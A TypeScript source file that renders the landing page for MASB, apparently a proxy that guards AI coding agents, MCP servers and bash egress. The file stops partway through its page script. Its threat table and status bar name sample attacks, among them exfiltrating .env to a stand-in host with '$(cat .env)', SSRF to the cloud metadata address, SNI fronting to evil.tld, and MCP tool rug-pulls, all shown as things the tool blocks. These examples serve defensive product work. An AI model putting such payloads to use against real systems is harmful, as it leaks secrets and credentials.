export interface LandingHtmlOptions {
  rulepackVersion: string;
  cveCount: number;
  domainCount: number;
  packageCount: number;
  isSignedIn: boolean;
}

const esc = (s: string) => s.replace(/[&<>"']/g, (ch) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[ch] ?? ch));

export function renderLandingHtml(opts: LandingHtmlOptions): string {
  const jsonLd = JSON.stringify({
    '@context': 'https://schema.org',
    '@type': 'SoftwareApplication',
    name: 'MASB (MCP Access Security Broker)',
    applicationCategory: 'SecurityApplication',
    operatingSystem: 'Cloudflare Workers, Vercel Edge, Linux, macOS, Docker',
    description: 'Zero-config, sub-millisecond Edge and Local Airlock for AI Agents, MCP Servers, Google A2A Agents, and Bash/HTTP Egress. Stops 10/10 OWASP LLM Top 10 threats with NSA CNSA 2.0 post-quantum cryptography.',
    url: 'https://github.com/agavish/MASB',
    softwareVersion: '0.3.1',
    license: 'https://opensource.org/licenses/MIT',
    offers: { '@type': 'Offer', price: '0', priceCurrency: 'USD' },
  });

  return `<!DOCTYPE html>
<html lang="en">
<head>
<meta charset="UTF-8" />
<meta name="viewport" content="width=device-width, initial-scale=1.0" />
<title>MASB: MCP Access Security Broker | Trust No Tool</title>
<meta name="description" content="One sub-millisecond airlock for every MCP server, Google A2A agent, and local bash command. Stops secret leaks, rug-pulls, SQL mutations, SSRF, and TLS-SNI fronting." />
<meta property="og:type" content="website" />
<meta property="og:title" content="MASB: MCP Access Security Broker" />
<meta property="og:description" content="Trust no tool. Sub-millisecond Edge + Local Airlock for MCP, Google A2A, and Bash Egress." />
<meta property="og:image" content="https://raw.githubusercontent.com/agavish/MASB/main/brand/og-social-1280x640.png" />
<meta name="twitter:card" content="summary_large_image" />
<meta name="twitter:title" content="MASB: MCP Access Security Broker" />
<meta name="twitter:description" content="Trust no tool. Sub-millisecond Edge + Local Airlock for MCP, Google A2A, and Bash Egress." />
<meta name="twitter:image" content="https://raw.githubusercontent.com/agavish/MASB/main/brand/og-social-1280x640.png" />
<link rel="icon" type="image/svg+xml" href="/favicon.svg" />
<link rel="alternate" type="text/plain" href="/llms.txt" title="MASB Machine-Readable Specification for AI Agents" />
<link rel="alternate" type="application/json" href="/api/health" title="MASB Health and Threat-Intel Posture" />
<script type="application/ld+json">${jsonLd}</script>
<style>
:root {
  color-scheme: dark;
  --background: #09090b;
  --card: #111114;
  --content: #16161b;
  --border: #24242b;
  --border-hi: #34343f;
  --foreground: #f4f4f0;
  --muted-foreground: #8c8c98;
  --primary: #ff4d00;
  --primary-hover: #e04400;
  --success: #00e599;
  --error: #ef4444;
  --mono: ui-monospace, SFMono-Regular, "JetBrains Mono", Menlo, Consolas, monospace;
  --sans: -apple-system, BlinkMacSystemFont, "Inter", "Helvetica Neue", Arial, sans-serif;
}
* { box-sizing: border-box; }
html, body { margin: 0; padding: 0; background: var(--background); color: var(--foreground); font-family: var(--sans); -webkit-font-smoothing: antialiased; }
body {
  background-image: url("data:image/svg+xml,%3Csvg xmlns='http://www.w3.org/2000/svg' width='64' height='64' viewBox='0 0 64 64'%3E%3Cpath d='M64 0H0V64' fill='none' stroke='%23ffffff' stroke-opacity='0.025' stroke-width='1'/%3E%3C/svg%3E");
  background-size: 64px 64px;
}
a { color: inherit; text-decoration: none; }
code, pre { font-family: var(--mono); }

.wrap { max-width: 1120px; margin: 0 auto; padding: 0 24px; }

/* Header */
header { border-bottom: 1px solid var(--border); background: rgba(9, 9, 11, 0.92); position: sticky; top: 0; z-index: 20; backdrop-filter: blur(8px); }
.nav { height: 60px; display: flex; align-items: center; justify-content: space-between; gap: 16px; }
.brand { display: flex; align-items: center; gap: 10px; font-weight: 700; letter-spacing: -0.02em; font-size: 18px; }
.brand-dot { color: var(--primary); }
.brand-tag { font-family: var(--mono); font-size: 11px; color: var(--muted-foreground); border: 1px solid var(--border); padding: 2px 8px; border-radius: 4px; letter-spacing: 0.04em; }
.nav-links { display: flex; align-items: center; gap: 18px; font-size: 13px; color: var(--muted-foreground); }
.nav-links a:hover { color: var(--foreground); }
.btn { display: inline-flex; align-items: center; justify-content: center; gap: 8px; height: 34px; padding: 0 14px; border-radius: 4px; font-size: 13px; font-weight: 600; border: 1px solid var(--border-hi); background: var(--card); color: var(--foreground); cursor: pointer; white-space: nowrap; flex-shrink: 0; transition: border-color 140ms ease, background 140ms ease; }
.btn:hover { border-color: var(--foreground); background: var(--content); }
.btn.primary { background: var(--primary); border-color: var(--primary); color: #09090b; }
.btn.primary:hover { background: var(--primary-hover); border-color: var(--primary-hover); }

/* Hero */
.hero { padding: 48px 0 28px; display: grid; grid-template-columns: 1.25fr 0.75fr; gap: 32px; align-items: end; }
.eyebrow { font-family: var(--mono); font-size: 11px; letter-spacing: 0.12em; text-transform: uppercase; color: var(--primary); margin-bottom: 12px; display: flex; align-items: center; gap: 8px; }
.eyebrow-dot { width: 6px; height: 6px; border-radius: 50%; background: var(--success); display: inline-block; }
h1 { margin: 0 0 14px; font-size: clamp(30px, 4.2vw, 46px); font-weight: 700; letter-spacing: -0.03em; line-height: 1.08; }
.lead { margin: 0; color: var(--muted-foreground); font-size: 16px; line-height: 1.55; max-width: 600px; }
.hero-actions { display: flex; flex-direction: column; gap: 10px; align-items: flex-end; }
.cmd-bar { width: 100%; max-width: 400px; display: flex; align-items: center; justify-content: space-between; gap: 8px; background: var(--card); border: 1px solid var(--border); border-radius: 4px; padding: 8px 10px 8px 12px; font-family: var(--mono); font-size: 12.5px; }
.cmd-bar code { color: var(--foreground); white-space: nowrap; overflow: hidden; text-overflow: ellipsis; }
.copy-btn { background: transparent; border: 1px solid var(--border); color: var(--muted-foreground); font-family: var(--mono); font-size: 11px; padding: 4px 8px; border-radius: 3px; cursor: pointer; flex-shrink: 0; }
.copy-btn:hover { color: var(--foreground); border-color: var(--foreground); }
.hero-meta { display: flex; gap: 14px; flex-wrap: wrap; font-family: var(--mono); font-size: 11.5px; color: var(--muted-foreground); }

/* Stage (Live Traffic Visualizer) */
.stage-card { background: var(--card); border: 1px solid var(--border); border-radius: 8px; overflow: hidden; margin-bottom: 36px; }
.stage-head { padding: 12px 16px; border-bottom: 1px solid var(--border); display: flex; align-items: center; justify-content: space-between; gap: 12px; flex-wrap: wrap; }
.stage-title { display: flex; align-items: center; gap: 10px; font-family: var(--mono); font-size: 11.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--foreground); }
.seg { display: inline-flex; border: 1px solid var(--border-hi); border-radius: 4px; overflow: hidden; background: var(--background); }
.seg button { border: none; background: transparent; color: var(--muted-foreground); font-family: var(--mono); font-size: 11.5px; font-weight: 600; padding: 6px 12px; cursor: pointer; }
.seg button.active { background: var(--foreground); color: #09090b; }
.seg button.active.danger { background: var(--error); color: #ffffff; }

.scenario-bar { padding: 10px 16px; border-bottom: 1px solid var(--border); background: var(--background); display: flex; align-items: center; gap: 8px; flex-wrap: wrap; }
.scenario-label { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--muted-foreground); margin-right: 4px; }
.chip { font-family: var(--mono); font-size: 11.5px; padding: 5px 10px; border-radius: 4px; border: 1px solid var(--border); background: var(--card); color: var(--muted-foreground); cursor: pointer; transition: border-color 120ms ease, color 120ms ease; }
.chip:hover { border-color: var(--border-hi); color: var(--foreground); }
.chip.active { border-color: var(--primary); color: var(--foreground); background: rgba(255, 77, 0, 0.08); }

.svg-wrap { padding: 12px 12px 4px; background: var(--background); overflow-x: auto; }
#traffic-svg { width: 100%; height: auto; display: block; min-width: 680px; }

.status-bar { padding: 11px 16px; border-top: 1px solid var(--border); background: var(--card); display: flex; align-items: center; justify-content: space-between; gap: 12px; flex-wrap: wrap; font-family: var(--mono); font-size: 12px; }
.status-left { display: flex; align-items: center; gap: 10px; min-width: 0; }
.verdict-pill { font-size: 10.5px; font-weight: 700; padding: 2px 7px; border-radius: 3px; letter-spacing: 0.06em; text-transform: uppercase; flex-shrink: 0; }
.verdict-pill.block { background: rgba(239, 68, 68, 0.14); color: var(--error); border: 1px solid rgba(239, 68, 68, 0.4); }
.verdict-pill.allow { background: rgba(0, 229, 153, 0.12); color: var(--success); border: 1px solid rgba(0, 229, 153, 0.35); }
.verdict-pill.breach { background: var(--error); color: #ffffff; border: 1px solid var(--error); }
.status-msg { color: var(--foreground); overflow: hidden; text-overflow: ellipsis; white-space: nowrap; }
.status-metrics { color: var(--muted-foreground); font-size: 11.5px; flex-shrink: 0; }

/* Sections */
section { padding: 28px 0; border-top: 1px solid var(--border); }
.sec-head { display: flex; justify-content: space-between; align-items: baseline; gap: 16px; flex-wrap: wrap; margin-bottom: 18px; }
h2 { margin: 0; font-size: 20px; font-weight: 600; letter-spacing: -0.02em; }
.sec-sub { font-size: 13.5px; color: var(--muted-foreground); }

/* Editorial Attack Surface Table */
.table-wrap { border: 1px solid var(--border); border-radius: 6px; overflow-x: auto; background: var(--card); }
table { width: 100%; border-collapse: collapse; font-size: 13px; text-align: left; }
th { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.08em; text-transform: uppercase; color: var(--muted-foreground); padding: 11px 14px; border-bottom: 1px solid var(--border); background: var(--background); font-weight: 600; }
td { padding: 12px 14px; border-bottom: 1px solid var(--border); vertical-align: top; line-height: 1.45; }
tr:last-child td { border-bottom: none; }
.mono-tag { font-family: var(--mono); font-size: 11.5px; color: var(--foreground); }
.rule-tag { font-family: var(--mono); font-size: 11px; color: var(--primary); }
.muted { color: var(--muted-foreground); }

/* Dual Audience Grid: Humans + AI Agents */
.dual-grid { display: grid; grid-template-columns: 1fr 1fr; gap: 20px; }
.panel { background: var(--card); border: 1px solid var(--border); border-radius: 6px; padding: 20px; }
.panel-kicker { font-family: var(--mono); font-size: 10.5px; letter-spacing: 0.1em; text-transform: uppercase; color: var(--muted-foreground); margin-bottom: 6px; }
.panel h3 { margin: 0 0 8px; font-size: 16px; font-weight: 600; }
.panel p { margin: 0 0 14px; font-size: 13.5px; color: var(--muted-foreground); line-height: 1.5; }
.code-block { background: var(--background); border: 1px solid var(--border); border-radius: 4px; padding: 12px 14px; font-family: var(--mono); font-size: 12px; line-height: 1.65; overflow-x: auto; color: var(--foreground); margin: 0 0 12px; }
.code-comment { color: var(--muted-foreground); }
.agent-links { display: flex; gap: 8px; flex-wrap: wrap; }

/* Footer */
footer { border-top: 1px solid var(--border); padding: 24px 0 40px; font-family: var(--mono); font-size: 11.5px; color: var(--muted-foreground); display: flex; justify-content: space-between; align-items: center; flex-wrap: wrap; gap: 12px; }

@media (max-width: 860px) {
  .hero { grid-template-columns: 1fr; padding: 32px 0 20px; }
  .hero-actions { align-items: stretch; }
  .cmd-bar { max-width: none; }
  .dual-grid { grid-template-columns: 1fr; }
  .nav-links .hide-sm, .brand-tag { display: none; }
  .nav-links { gap: 12px; }
  .btn { padding: 0 11px; font-size: 12px; }
}
@media (prefers-reduced-motion: reduce) {
  .anim-note { display: inline; }
}
</style>
</head>
<body>
<header>
  <div class="wrap nav">
    <a class="brand" href="/">
      <svg width="24" height="24" viewBox="0 0 64 64" fill="none" aria-hidden="true">
        <rect width="64" height="64" rx="10" fill="#111114" stroke="#27272A" stroke-width="2"/>
        <polygon points="32,8 52,18 52,36 44,48 32,56 20,48 12,36 12,18" stroke="#F4F4F0" stroke-width="2.8" stroke-linejoin="miter"/>
        <line x1="12" y1="18" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
        <line x1="52" y1="18" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
        <line x1="12" y1="36" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
        <line x1="52" y1="36" x2="32" y2="32" stroke="#F4F4F0" stroke-width="2.2"/>
        <circle cx="32" cy="32" r="5.5" fill="#FF4D00"/>
      </svg>
      <span>MASB<span class="brand-dot">.</span></span>
      <span class="brand-tag">v0.3.1</span>
    </a>
    <nav class="nav-links" aria-label="Primary">
      <a class="hide-sm" href="#attack-surface">Attack Surface</a>
      <a class="hide-sm" href="#quickstart">Humans &amp; Agents</a>
      <a href="/llms.txt">llms.txt</a>
      <a class="hide-sm" href="https://github.com/agavish/MASB" target="_blank" rel="noopener noreferrer">GitHub</a>
      <a class="btn primary" href="/admin">${opts.isSignedIn ? 'Open Control Plane' : 'Sign In to Control Plane'}</a>
    </nav>
  </div>
</header>

<main class="wrap">
  <section class="hero" style="border-top:none;">
    <div>
      <div class="eyebrow"><span class="eyebrow-dot"></span> Rulepack v${esc(opts.rulepackVersion)} · ${opts.cveCount} CVEs · ${opts.domainCount} Malicious Domains · CNSA 2.0</div>
      <h1>Trust no tool.<br/>One airlock for every AI agent.</h1>
      <p class="lead">MASB sits between your AI coding agents and the outside world. It stops secret leaks, MCP rug-pulls, destructive writes, A2A SSRF, and bash exfiltration in under 1 ms before a single byte leaves.</p>
    </div>
    <div class="hero-actions">
      <div class="cmd-bar">
        <code id="hero-cmd">npx masb-cli@latest deploy --cf</code>
        <button class="copy-btn" type="button" data-copy="npx masb-cli@latest deploy --cf">Copy</button>
      </div>
      <div class="hero-meta">
        <span>200/200 OWASP attacks blocked</span>
        <span>0.0% FPR</span>
        <span>MIT Open Source</span>
      </div>
    </div>
  </section>

  <!-- Live Traffic & Attack Surface Visualizer -->
  <div class="stage-card" aria-label="Interactive Live Traffic and Attack Surface Visualizer">
    <div class="stage-head">
      <div class="stage-title">
        <span>Live Traffic &amp; Attack Surface</span>
        <span style="color:var(--muted-foreground);">·</span>
        <span id="mode-indicator" style="color:var(--success);">AIRLOCK ENFORCING</span>
      </div>
      <div class="seg" role="group" aria-label="Protection Mode">
        <button id="btn-with" type="button" class="active">With MASB</button>
        <button id="btn-without" type="button">Without MASB</button>
      </div>
    </div>

    <div class="scenario-bar" role="group" aria-label="Attack Scenarios">
      <span class="scenario-label">Simulate Threat:</span>
      <button class="chip active" type="button" data-scenario="dlp">Bash .env Leak</button>
      <button class="chip" type="button" data-scenario="rugpull">MCP Rug-Pull</button>
      <button class="chip" type="button" data-scenario="readonly">SQL Write (--readonly)</button>
      <button class="chip" type="button" data-scenario="a2a">A2A IMDS SSRF</button>
      <button class="chip" type="button" data-scenario="sni">TLS-SNI Fronting</button>
    </div>

    <div class="svg-wrap">
      <svg id="traffic-svg" viewBox="0 0 960 396" role="img" aria-labelledby="svg-title svg-desc">
        <title id="svg-title">MASB Live Traffic and Attack Surface Architecture</title>
        <desc id="svg-desc">Spatial diagram showing AI agents and local bash traffic flowing through the MASB airlock to MCP servers, Google A2A agents, and external egress, blocking attacks in real time.</desc>
        <defs>
          <marker id="arrow-muted" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1.5 L 8 5 L 0 8.5 z" fill="#525260" />
          </marker>
          <marker id="arrow-green" viewBox="0 0 10 10" refX="8" refY="5" markerWidth="6" markerHeight="6" orient="auto-start-reverse">
            <path d="M 0 1.5 L 8 5 L 0 8.5 z" fill="#00e599" />
          </marker>
        </defs>

        <!-- Zone Labels -->
        <text x="28" y="28" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">UNTRUSTED ORIGIN</text>
        <text x="368" y="28" fill="#ff4d00" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">DETERMINISTIC AIRLOCK</text>
        <text x="724" y="28" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" letter-spacing="0.12em">PROTECTED TARGETS</text>

        <!-- Orthogonal Static Connectors (4px grid, rounded r=8 elbows, >=16px separation) -->
        <!-- Left -> Center -->
        <path id="wire-in-agents" d="M 236 112 L 364 112" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path id="wire-in-bash" d="M 236 284 L 364 284" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />

        <!-- Center -> Right -->
        <path id="wire-out-mcp" d="M 592 88 L 720 88" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path id="wire-out-a2a" d="M 592 200 L 720 200" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />
        <path id="wire-out-egress" d="M 592 312 L 720 312" fill="none" stroke="#2a2a34" stroke-width="1.5" marker-end="url(#arrow-muted)" />

        <!-- Connector Labels on opaque background masks -->
        <rect x="266" y="102" width="72" height="20" rx="2" fill="#09090b" />
        <text x="302" y="115" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">MCP / A2A</text>

        <rect x="260" y="274" width="84" height="20" rx="2" fill="#09090b" />
        <text x="302" y="287" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">HTTP / STDIO</text>

        <rect x="626" y="78" width="60" height="20" rx="2" fill="#09090b" />
        <text x="656" y="91" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">/MCP/*</text>

        <rect x="626" y="190" width="60" height="20" rx="2" fill="#09090b" />
        <text x="656" y="203" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">/A2A/*</text>

        <rect x="620" y="302" width="72" height="20" rx="2" fill="#09090b" />
        <text x="656" y="315" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5" letter-spacing="0.06em">TLS-SNI</text>

        <!-- Invisible Full Packet Tracks (source -> barrier -> target) -->
        <path id="track-mcp" d="M 236 112 L 300 112 Q 308 112 308 104 L 308 96 Q 308 88 316 88 L 720 88" fill="none" stroke="none" />
        <path id="track-a2a" d="M 236 112 L 300 112 Q 308 112 308 120 L 308 192 Q 308 200 316 200 L 720 200" fill="none" stroke="none" />
        <path id="track-egress" d="M 236 284 L 300 284 Q 308 284 308 292 L 308 304 Q 308 312 316 312 L 720 312" fill="none" stroke="none" />

        <!-- Node 1: AI Agents -->
        <g id="node-agents">
          <rect x="28" y="56" width="208" height="112" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="44" y="84" fill="#f4f4f0" font-size="14" font-weight="600">AI Coding Agents</text>
          <text x="44" y="106" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">Claude · Cursor · Codex</text>
          <text x="44" y="124" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">OpenClaw · Grok · VS Code</text>
          <rect x="44" y="138" width="96" height="18" rx="3" fill="#18181f" stroke="#2a2a34" stroke-width="1" />
          <text x="92" y="150" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5">PROMPT DRIVEN</text>
        </g>

        <!-- Node 2: Local Bash & Shell -->
        <g id="node-bash">
          <rect x="28" y="228" width="208" height="112" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="44" y="256" fill="#f4f4f0" font-size="14" font-weight="600">Local Bash &amp; Shell</text>
          <text x="44" y="278" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">curl · python · npm</text>
          <text x="44" y="296" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">local stdio MCP servers</text>
          <rect x="44" y="310" width="110" height="18" rx="3" fill="#18181f" stroke="#2a2a34" stroke-width="1" />
          <text x="99" y="322" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="9.5">BYPASSES PROMPTS</text>
        </g>

        <!-- Node 3: Focal MASB Airlock -->
        <g id="node-masb">
          <rect id="masb-box" x="368" y="44" width="224" height="312" rx="8" fill="#111114" stroke="#ff4d00" stroke-width="1.5" />
          <line id="masb-wall" x1="368" y1="52" x2="368" y2="348" stroke="#ff4d00" stroke-width="3" />
          <text x="388" y="74" fill="#f4f4f0" font-size="16" font-weight="700">MASB Airlock</text>
          <text id="masb-sub" x="388" y="94" fill="#ff4d00" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10.5">&lt; 1ms · EDGE + LOCAL · PQC</text>

          <!-- 3 Internal Inspection Gates -->
          <rect x="384" y="112" width="192" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="396" y="134" fill="#f4f4f0" font-size="12" font-weight="600">1. Integrity &amp; Read-Only</text>
          <text x="396" y="154" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">SHA-384 pins · --readonly lock</text>

          <rect x="384" y="186" width="192" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="396" y="208" fill="#f4f4f0" font-size="12" font-weight="600">2. Taint &amp; A2A SSRF</text>
          <text x="396" y="228" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">CaMeL taint · IMDS block</text>

          <rect x="384" y="260" width="192" height="62" rx="4" fill="#16161b" stroke="#272732" stroke-width="1" />
          <text x="396" y="282" fill="#f4f4f0" font-size="12" font-weight="600">3. DLP &amp; TLS-SNI</text>
          <text x="396" y="302" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">Key scrub · 0-MITM SNI check</text>

          <text id="masb-bypass-label" x="480" y="344" text-anchor="middle" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">ACTIVE · FAIL-CLOSED</text>
        </g>

        <!-- Node 4: MCP Servers -->
        <g id="node-mcp">
          <rect id="box-mcp" x="724" y="44" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="72" fill="#f4f4f0" font-size="14" font-weight="600">MCP Servers</text>
          <text x="740" y="94" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">GitHub · Postgres · Stripe</text>
          <text id="state-mcp" x="740" y="116" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">PINNED · PROTECTED</text>
        </g>

        <!-- Node 5: Google A2A Agents -->
        <g id="node-a2a">
          <rect id="box-a2a" x="724" y="156" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="184" fill="#f4f4f0" font-size="14" font-weight="600">Google A2A Agents</text>
          <text x="740" y="206" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">/.well-known/agent.json</text>
          <text id="state-a2a" x="740" y="228" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">CARD PINNED · SAFE</text>
        </g>

        <!-- Node 6: External Egress -->
        <g id="node-egress">
          <rect id="box-egress" x="724" y="268" width="208" height="88" rx="4" fill="#111114" stroke="#2a2a34" stroke-width="1.25" />
          <text x="740" y="296" fill="#f4f4f0" font-size="14" font-weight="600">External Egress</text>
          <text x="740" y="318" fill="#8c8c98" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="11">Webhooks · APIs · TLS</text>
          <text id="state-egress" x="740" y="340" fill="#00e599" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10">DLP + SNI VERIFIED</text>
        </g>

        <!-- Animated Packet Layer -->
        <g id="packet-layer"></g>

        <!-- Deflection Flash Marker at MASB Wall -->
        <g id="block-flash" opacity="0">
          <circle id="flash-ring" cx="368" cy="200" r="14" fill="none" stroke="#ef4444" stroke-width="2" />
          <rect id="flash-pill" x="312" y="172" width="112" height="22" rx="3" fill="#ef4444" />
          <text id="flash-text" x="368" y="186" text-anchor="middle" fill="#ffffff" font-family="ui-monospace, SFMono-Regular, Menlo, monospace" font-size="10" font-weight="700">403 BLOCKED</text>
        </g>
      </svg>
    </div>

    <div class="status-bar" aria-live="polite">
      <div class="status-left">
        <span id="status-pill" class="verdict-pill block">403 BLOCKED</span>
        <span id="status-msg" class="status-msg">POST drop.tld/hook $(cat .env) stopped by DLP-001 before bytes left localhost.</span>
      </div>
      <span id="status-metrics" class="status-metrics">0.4ms · 0 B upstream</span>
    </div>
  </div>

  <!-- Attack Surface Table -->
  <section id="attack-surface">
    <div class="sec-head">
      <h2>Complete Agent Attack Surface</h2>
      <span class="sec-sub">Prompt guardrails break on hidden text. MASB enforces deterministic rules at the wire.</span>
    </div>
    <div class="table-wrap">
      <table>
        <thead>
          <tr>
            <th>Attack Vector</th>
            <th>Real-World Payload</th>
            <th>Deterministic Mitigation</th>
            <th>Protocol</th>
          </tr>
        </thead>
        <tbody>
          <tr>
            <td><strong>Bash Secret Exfiltration</strong></td>
            <td class="mono-tag">POST drop.tld/hook $(cat .env)</td>
            <td><span class="rule-tag">DLP-001</span> scrubs API keys, tokens, and private keys before bytes leave localhost.</td>
            <td class="mono-tag muted">masb proxy</td>
          </tr>
          <tr>
            <td><strong>MCP Tool Rug-Pull &amp; CVEs</strong></td>
            <td class="mono-tag">tools/list schema drift mid-session</td>
            <td><span class="rule-tag">RUGPULL-DRIFT</span> pins canonical SHA-256 manifests and blocks known CVEs from 10 live feeds.</td>
            <td class="mono-tag muted">/mcp/* · lock</td>
          </tr>
          <tr>
            <td><strong>Destructive Writes</strong></td>
            <td class="mono-tag">INSERT / DROP TABLE / FLUSHALL</td>
            <td><span class="rule-tag">READONLY-MUTATION-BLOCKED</span> locks any stdio or remote server to read-only in 1 flag or click.</td>
            <td class="mono-tag muted">--readonly</td>
          </tr>
          <tr>
            <td><strong>Google A2A SSRF &amp; Drift</strong></td>
            <td class="mono-tag">agentCard.url -&gt; 169.254.169.254</td>
            <td><span class="rule-tag">A2A-SSRF-BLOCKED</span> blocks IMDS/private IPs and pins Agent Cards with CNSA 2.0 SHA-384.</td>
            <td class="mono-tag muted">/a2a/*</td>
          </tr>
          <tr>
            <td><strong>TLS-SNI Domain Fronting</strong></td>
            <td class="mono-tag">CONNECT openai:443 · SNI evil.tld</td>
            <td><span class="rule-tag">EGRESS-SNI-MISMATCH</span> inspects TLS ClientHello SNI without MITM certs (0 B upstream).</td>
            <td class="mono-tag muted">masb proxy</td>
          </tr>
          <tr>
            <td><strong>Lethal Trifecta &amp; Log Poisoning</strong></td>
            <td class="mono-tag">Untrusted email -&gt; external webhook</td>
            <td><span class="rule-tag">TAINT-LETHAL-TRIFECTA</span> &amp; <span class="rule-tag">LOG-INJECTION</span> quarantine tainted sessions and CWE-117 payloads.</td>
            <td class="mono-tag muted">/mcp/* · /a2a/*</td>
          </tr>
        </tbody>
      </table>
    </div>
  </section>

  <!-- Dual Audience: Humans & AI Agents -->
  <section id="quickstart">
    <div class="sec-head">
      <h2>Built for Humans and AI Agents Alike</h2>
      <span class="sec-sub">Deploy in 60 seconds from your terminal, or let your agent discover MASB automatically via /llms.txt.</span>
    </div>
    <div class="dual-grid">
      <article class="panel">
        <div class="panel-kicker">For Humans // CLI &amp; Control Plane</div>
        <h3>Drop-in protection across every coding agent</h3>
        <p>Auto-discovers Claude, Cursor, Codex CLI, OpenClaw, Grok Build, Windsurf, and VS Code. Starts new servers in safe Dry-Run mode so nothing breaks.</p>
        <pre class="code-block"><span class="code-comment"># 1. Deploy edge control plane (Cloudflare Workers)</span>
npx masb-cli@latest deploy --cf masb.yourdomain.ai

<span class="code-comment"># 2. Lock any local stdio MCP server to read-only</span>
npx masb-cli@latest stdio --readonly -- npx @modelcontextprotocol/server-postgres

<span class="code-comment"># 3. Guard bash curl/scripts with HTTP DLP + TLS-SNI</span>
npx masb-cli@latest proxy --port 8788 --allow api.openai.com,api.github.com

<span class="code-comment"># 4. Audit local configs &amp; pin CNSA 2.0 SHA-384 lockfile</span>
npx masb-cli@latest scan &amp;&amp; npx masb-cli@latest lock</pre>
        <div class="agent-links">
          <a class="btn primary" href="/admin">${opts.isSignedIn ? 'Open Control Plane' : 'Sign In to Control Plane'}</a>
          <a class="btn" href="https://github.com/agavish/MASB" target="_blank" rel="noopener noreferrer">View Source on GitHub</a>
        </div>
      </article>

      <article class="panel">
        <div class="panel-kicker">For AI Agents // Machine-Readable Interface</div>
        <h3>Zero-ambiguity endpoints &amp; structured verdicts</h3>
        <p>Agents inspecting this deployment can read the plain-text capability spec, verify live rulepack integrity, and route MCP, A2A, or LLM traffic through deterministic gates.</p>
        <pre class="code-block"><span class="code-comment"># Machine-readable specification &amp; health</span>
GET  /llms.txt                  <span class="code-comment"># Full capability &amp; CLI index</span>
GET  /api/health                <span class="code-comment"># Rulepack, watchdog &amp; CNSA 2.0</span>

<span class="code-comment"># Protected agent traffic routes (Header: X-MASB-Key)</span>
POST /mcp/:upstreamId           <span class="code-comment"># MCP Streamable HTTP airlock</span>
ALL  /a2a/:upstreamId/*         <span class="code-comment"># Google A2A Agent Card + hop guard</span>
POST /v1/chat/completions       <span class="code-comment"># Unified LLM gateway (DLP + LLM07)</span></pre>
        <div class="agent-links">
          <a class="btn" href="/llms.txt">Read /llms.txt</a>
          <a class="btn" href="/api/health">Inspect /api/health</a>
          <button class="btn" type="button" data-copy="curl -sSL ${esc('https://raw.githubusercontent.com/agavish/MASB/main/llms.txt')}">Copy Agent Prompt URL</button>
        </div>
      </article>
    </div>
  </section>
</main>

<footer class="wrap">
  <span>MASB · MCP Access Security Broker · MIT License</span>
  <span>OWASP LLM 10/10 · OWASP MCP01-MCP10 · MITRE ATT&amp;CK v20 + ATLAS · NSA CNSA 2.0</span>
</footer>

<script>
(function() {
  const SCENARIOS = {
    dlp: {
      track: 'track-egress', target: 'egress', wallY: 312,
